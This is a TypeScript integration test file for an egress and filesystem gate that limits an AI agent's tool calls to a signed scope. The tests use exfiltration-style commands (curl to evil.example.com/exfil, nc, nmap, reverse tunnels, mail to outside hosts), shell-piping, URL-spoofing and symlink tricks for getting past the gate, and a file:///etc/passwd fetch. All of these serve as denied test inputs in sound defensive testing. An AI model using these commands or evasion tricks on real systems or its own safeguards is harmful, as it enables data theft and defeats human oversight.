/**
 * Integration tests for the exec-broker PreToolUse gates (`kit gate-egress` / `kit gate-fs`):
 * spawn the REAL compiled CLI with a hook payload on stdin, in a temp project, and assert on
 * the exit code — exactly how an agent harness runs the gate. exit 0 = allow, exit 2 = deny.
 */
import { describe, it, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdtempSync, writeFileSync, rmSync, mkdirSync, symlinkSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { loadOrCreateIdentity } from "../identity.js";
import { PROFILE_FILE } from "../profile/schema.js";
import { signProfile } from "../profile/sign.js";
import { rmTemp } from "../temp-cleanup.test-support.js";

const CLI = fileURLToPath(new URL("../cli.js", import.meta.url));

let idDir: string;
let proj: string;
let savedIdEnv: string | undefined;

const SCOPED = `version = 1
[scope]
egress = ["api.acme.com"]
fs = ["src"]
`;

function runGate(gate: string, payload: unknown): { status: number | null; stderr: string } {
  const res = spawnSync(process.execPath, [CLI, gate], {
    input: JSON.stringify(payload),
    cwd: proj,
    encoding: "utf8",
    env: {
      ...process.env,
      KIT_IDENTITY_DIR: idDir,
      KIT_NON_INTERACTIVE: "1",
      KIT_NO_UPDATE_CHECK: "1",
      KIT_BUMBLEBEE: "0",
      KIT_NO_FAILURE_SIM: "1",
    },
  });
  return { status: res.status, stderr: res.stderr ?? "" };
}

const bash = (command: string) => ({ tool_name: "Bash", tool_input: { command } });
const write = (file_path: string) => ({
  tool_name: "Write",
  tool_input: { file_path, content: "x" },
});

beforeEach(async () => {
  idDir = mkdtempSync(join(tmpdir(), "kit-id-"));
  proj = mkdtempSync(join(tmpdir(), "kit-gates-"));
  savedIdEnv = process.env.KIT_IDENTITY_DIR;
  process.env.KIT_IDENTITY_DIR = idDir;
  loadOrCreateIdentity();
  writeFileSync(join(proj, PROFILE_FILE), SCOPED);
  mkdirSync(join(proj, "src"), { recursive: true }); // the declared [scope].fs root exists, as in a real project
  await signProfile(proj);
});

afterEach(() => {
  if (savedIdEnv === undefined) delete process.env.KIT_IDENTITY_DIR;
  else process.env.KIT_IDENTITY_DIR = savedIdEnv;
  rmTemp(idDir);
  rmTemp(proj);
});

describe("kit gate-egress (subprocess)", () => {
  it("allows an in-scope host and non-network commands", () => {
    assert.equal(runGate("gate-egress", bash("curl https://api.acme.com/v1")).status, 0);
    assert.equal(runGate("gate-egress", bash("npm test")).status, 0);
  });

  it("denies a database, cache or mail connection string to an off-scope host, as an http URL", () => {
    for (const command of [
      "psql 'postgres://u:p@db.other.example:5432/app'",
      "redis-cli -u rediss://:p@cache.other.example:6379",
      "mongosh mongodb://api.acme.com,db.other.example/app",
    ]) {
      const r = runGate("gate-egress", bash(command));
      assert.equal(r.status, 2, command);
      assert.match(r.stderr, /outside the signed egress scope/, command);
    }
    for (const command of [
      "psql 'postgres://u:p@api.acme.com:5432/app'",
      "psql app",
      "psql postgres://u:p@localhost:5432/app",
      "curl http://localhost:5432/app",
    ])
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
  });

  it("denies (exit 2) an off-scope host with an honest reason", () => {
    const r = runGate("gate-egress", bash("curl https://evil.example.com/x"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /outside the signed egress scope/);
    assert.ok(r.stderr.includes("outside the signed egress scope: evil.example.com"), r.stderr);
  });

  it("denies ALL network targets when the scope is unsigned (wired gate grants nothing)", () => {
    rmSync(join(proj, ".kit-profile.sig"), { force: true });
    const r = runGate("gate-egress", bash("curl https://api.acme.com/v1"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /no verified scope/);
  });

  it("fails open only on a non-command / unparseable envelope", () => {
    assert.equal(runGate("gate-egress", { tool_name: "Read", tool_input: {} }).status, 0);
  });

  it("enforces scheme-less curl/wget targets (the common bypass): off-scope denied, in-scope allowed", () => {
    const off = runGate("gate-egress", bash("curl evil.example.com/exfil"));
    assert.equal(off.status, 2);
    assert.match(off.stderr, /evil\.example\.com/);
    assert.equal(runGate("gate-egress", bash("curl api.acme.com/v1")).status, 0);
  });
});

describe("kit gate-egress: git remotes (subprocess)", () => {
  const git = (...args: string[]) =>
    assert.equal(spawnSync("git", args, { cwd: proj, encoding: "utf8" }).status, 0);
  beforeEach(() => {
    git("init", "-q");
    git("remote", "add", "origin", "https://api.acme.com/org/repo.git");
    git("remote", "add", "evil", "git@evil.example.com:org/repo.git");
  });

  it("checks a named remote's host against the signed scope", () => {
    assert.equal(runGate("gate-egress", bash("git push origin main")).status, 0);
    const r = runGate("gate-egress", bash("git push evil main"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: evil.example.com"), r.stderr);
  });

  it("denies a remote git cannot resolve as an unknown host", () => {
    const r = runGate("gate-egress", bash("git fetch nosuch"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /unknown host .*nosuch/);
  });

  it("denies git remotes too when no verified scope exists (fail-closed)", () => {
    rmSync(join(proj, ".kit-profile.sig"), { force: true });
    const r = runGate("gate-egress", bash("git push evil main"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /no verified scope/);
  });
});

describe("kit gate-fs (subprocess)", () => {
  it("allows a write inside the signed fs scope", () => {
    assert.equal(runGate("gate-fs", write("src/index.ts")).status, 0);
  });

  it("denies (exit 2) a write outside the signed fs scope", () => {
    const r = runGate("gate-fs", write("secrets/creds.txt"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /outside the signed fs scope/);
  });

  it("denies a traversal escape out of the project root", () => {
    assert.equal(runGate("gate-fs", write("../outside.txt")).status, 2);
  });

  it("denies writes when the profile was tampered after signing (fail-closed)", () => {
    writeFileSync(join(proj, PROFILE_FILE), SCOPED.replace("src", "anything"));
    const r = runGate("gate-fs", write("src/index.ts"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /no verified scope/);
  });

  it("passes non-write tool calls through", () => {
    assert.equal(runGate("gate-fs", bash("ls")).status, 0);
  });

  it("denies a write through a symlink that escapes the signed root (realpath parity with broker)", () => {
    // A symlink INSIDE the signed `src` root pointing outside the project passes the pure
    // string-containment check but must be caught by the symlink-aware realpath check — exactly
    // what the canonical broker does. Without it the write escapes [scope].fs. (src/ is created in beforeEach.)
    symlinkSync(tmpdir(), join(proj, "src", "out")); // src/out -> outside the project
    const r = runGate("gate-fs", write("src/out/evil.txt"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /outside the signed fs scope/);
  });
});

describe("kit gate-egress: bare-host network tools (subprocess)", () => {
  // kit-research decepticon-vs-kit E4; owner decision 2026-11-25: these passed with no verified
  // scope, where `curl https://…` was denied.
  const unsigned = () => rmSync(join(proj, ".kit-profile.sig"), { force: true });

  it("denies nc, ping and nmap with no verified scope, as it denies a URL", () => {
    unsigned();
    for (const command of ["nc h.example 443", "ping h.example", "nmap -sS 10.0.0.5"]) {
      const r = runGate("gate-egress", bash(command));
      assert.equal(r.status, 2, command);
      assert.match(r.stderr, /network egress to .+ denied — no verified scope\/RoE/);
    }
  });

  it("allows loopback by default unless a tunnel or proxy runs in the same command", () => {
    unsigned();
    assert.equal(runGate("gate-egress", bash("curl http://127.0.0.1:5432/")).status, 0);
    assert.equal(runGate("gate-egress", bash("nc 127.0.0.1 5432")).status, 0);
    assert.equal(runGate("gate-egress", bash("dig @127.0.0.1 localhost")).status, 0);
    assert.equal(
      runGate("gate-egress", bash("ngrok http 5432 && curl http://127.0.0.1:5432/")).status,
      2,
    );
    assert.equal(
      runGate("gate-egress", bash("ssh -R 8080:127.0.0.1:5432 host && curl http://127.0.0.1:5432/"))
        .status,
      2,
    );
  });

  it("allows an in-scope host and denies an off-scope one under a verified scope", () => {
    assert.equal(runGate("gate-egress", bash("nc api.acme.com 443")).status, 0);
    assert.equal(runGate("gate-egress", bash("ssh -p 22 deploy@api.acme.com uptime")).status, 0);
    const r = runGate("gate-egress", bash("ssh deploy@h.example"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: h.example"), r.stderr);
  });

  it("never matches an address range to a scope entry", () => {
    const r = runGate("gate-egress", bash("nmap 10.0.0.0/24"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /10\.0\.0\.0\/24/);
  });

  it("passes a hostname that is not in a tool's target position", () => {
    unsigned();
    for (const command of [
      'git commit -m "ping h.example"',
      'git commit -m "fix; nc h.example 443"',
      "echo nc h.example 443",
      "grep nmap notes.txt",
      "grep -r 'ssh h.example' docs",
    ]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });
});

describe("kit gate-egress: mail tools (subprocess)", () => {
  // kit-research forge-datalog-runtime-monitor-vs-kit: on main, `mail -s audit auditor@other.example
  // < notes.md` passed with no verified scope, a declared limit of bare-hosts.ts.
  const unsigned = () => rmSync(join(proj, ".kit-profile.sig"), { force: true });

  it("denies a mail tool's recipient domain with no verified scope", () => {
    unsigned();
    for (const command of [
      "mail -s audit auditor@other.example < notes.md",
      "sendmail auditor@other.example < notes.md",
      "swaks --to auditor@other.example --server smtp.other.example",
      "sendmail -t < message.eml",
    ]) {
      const r = runGate("gate-egress", bash(command));
      assert.equal(r.status, 2, command);
      assert.match(r.stderr, /network egress to .+ denied — no verified scope\/RoE/);
    }
  });

  it("passes a recipient inside a signed scope and denies one outside it", async () => {
    writeFileSync(join(proj, PROFILE_FILE), 'version = 1\n[scope]\negress = ["other.example"]\n');
    await signProfile(proj);
    assert.equal(runGate("gate-egress", bash("mail -s audit x@other.example < n.md")).status, 0);
    const r = runGate("gate-egress", bash("mail -s audit x@h.example < n.md"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: h.example"), r.stderr);
  });

  it("passes reading the local mailbox and reading the manual", () => {
    unsigned();
    for (const command of ["mail", "man mail", "mail -f ~/mbox"]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });
});

describe("kit gate-egress: program text fed to a shell (subprocess)", () => {
  // kit-research nadella-fire-physics-vs-kit: `bash -c '…'` was read one level in, but a
  // here-string, an `eval` argument and a literal piped into a shell were not, and passed.
  it("reads a here-string, an eval argument and a literal piped into a shell", () => {
    for (const command of [
      "bash <<< 'nc other.example 80'",
      'bash<<<"nc other.example 80"',
      "eval 'nc other.example 80'",
      "echo 'nc other.example 80' | bash",
      "echo 'ssh other.example' | sh",
      "printf 'nslookup x.other.example' | bash",
      "printf 'nc %s 80\\n' other.example | bash",
      "echo -n 'nc other.example 80' |& bash -s",
    ]) {
      const r = runGate("gate-egress", bash(command));
      assert.equal(r.status, 2, command);
      assert.match(r.stderr, /outside the signed egress scope: .*other\.example/, command);
    }
  });

  it("passes the same text when no shell runs it", () => {
    for (const command of [
      "echo 'nc other.example 80' > notes.txt",
      "echo 'nc other.example 80' | cat",
      "cat <<< 'nc other.example 80'",
      "echo hi | cat",
      "ls -la",
      "git status",
    ]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });
});

describe("kit gate-egress: bare addresses to curl/wget (subprocess)", () => {
  // Owner decision 2026-11-26: `curl 10.0.0.5` and `curl localhost:3000` passed with no verified
  // scope, where `curl http://127.0.0.1` was denied.
  const unsigned = () => rmSync(join(proj, ".kit-profile.sig"), { force: true });

  it("denies a bare non-loopback address with no verified scope, and allows loopback", () => {
    unsigned();
    const r = runGate("gate-egress", bash("curl 10.0.0.5"));
    assert.equal(r.status, 2, "curl 10.0.0.5");
    assert.match(r.stderr, /network egress to .+ denied — no verified scope\/RoE/);
    for (const command of ["curl localhost:3000", "curl -g [::1]:3000"]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });

  it("checks a bare address against the scope with the URL matcher", () => {
    const r = runGate("gate-egress", bash("curl 10.0.0.5:8080/x"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: 10.0.0.5"), r.stderr);
    assert.equal(runGate("gate-egress", bash("curl -o out.json api.acme.com/x")).status, 0);
  });

  it("passes a command whose address is not a target", () => {
    unsigned();
    for (const command of ["echo 10.0.0.5", "git commit -m 'curl 10.0.0.5'"]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });
});

describe("kit gate-egress: curl URL globbing (subprocess)", () => {
  // `curl 10.0.0.[1-5]` and `curl http://h[1-3].example` passed with no verified scope.
  const unsigned = () => rmSync(join(proj, ".kit-profile.sig"), { force: true });

  it("denies a glob with no verified scope, bounded or not, as it denies a URL", () => {
    unsigned();
    for (const command of [
      "curl 10.0.0.[1-5]",
      "curl http://h[1-3].example",
      "curl 'h[1-999].example'",
    ]) {
      const r = runGate("gate-egress", bash(command));
      assert.equal(r.status, 2, command);
      assert.match(r.stderr, /network egress to .+ denied — no verified scope\/RoE/);
    }
  });

  it("allows a glob under a scope only when every expansion is in scope", () => {
    assert.equal(runGate("gate-egress", bash("curl 'https://api.acme.com{/a,/b}'")).status, 0);
    const r = runGate("gate-egress", bash("curl 'https://{api,www}.acme.com/x'"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: www.acme.com\n"), r.stderr);
    const unbounded = runGate("gate-egress", bash("curl 'api.acme.com:[1-100]'"));
    assert.equal(unbounded.status, 2);
    assert.ok(unbounded.stderr.includes("(unexpanded curl glob)"), unbounded.stderr);
  });

  it("does not read a bundled option's value as a target", () => {
    for (const command of [
      "curl -so out.json https://api.acme.com/x",
      "curl -sSo out.json api.acme.com/x",
      "curl -Lo out.json https://api.acme.com/x",
      "curl -fsSLo out.json https://api.acme.com/x",
      "curl 'api.acme.com/img[1-999].png'",
    ]) {
      assert.equal(runGate("gate-egress", bash(command)).status, 0, command);
    }
  });
});

describe("kit gate-egress: Claude Code WebFetch (subprocess)", () => {
  const fetch = (url: unknown) => ({ tool_name: "WebFetch", tool_input: { url, prompt: "x" } });

  it("allows an in-scope host and denies an off-scope one", () => {
    assert.equal(runGate("gate-egress", fetch("https://api.acme.com/v1/docs")).status, 0);
    const r = runGate("gate-egress", fetch("https://evil.example.com/x"));
    assert.equal(r.status, 2);
    assert.ok(r.stderr.includes("outside the signed egress scope: evil.example.com"), r.stderr);
  });

  it("denies every fetch with no verified scope", () => {
    rmSync(join(proj, ".kit-profile.sig"), { force: true });
    const r = runGate("gate-egress", fetch("https://api.acme.com/v1"));
    assert.equal(r.status, 2);
    assert.match(r.stderr, /no verified scope/);
  });

  it("fails closed on a URL it cannot parse or a non-http(s) scheme", () => {
    for (const url of [
      "not a url",
      "",
      42,
      "api.acme.com/v1",
      "file:///etc/passwd",
      "ftp://api.acme.com/",
    ]) {
      const r = runGate("gate-egress", fetch(url));
      assert.equal(r.status, 2, `${JSON.stringify(url)}: ${r.stderr}`);
      assert.match(r.stderr, /WebFetch URL/);
    }
    assert.equal(runGate("gate-egress", { tool_name: "WebFetch", tool_input: {} }).status, 2);
  });

  it("checks the parsed host, not the text: userinfo, fragment, backslash and IDN tricks", () => {
    for (const url of [
      "https://api.acme.com@evil.example.com/",
      "https://evil.example.com#@api.acme.com",
      "https://evil.example.com\\@api.acme.com",
      "https://api.acme.com.evil.example.com/",
      "https://api.acmе.com/", // Cyrillic "е": punycode, never the ASCII host
    ]) {
      assert.equal(runGate("gate-egress", fetch(url)).status, 2, url);
    }
    assert.equal(runGate("gate-egress", fetch("https://user:pw@API.ACME.COM:8443/x")).status, 0);
  });
});
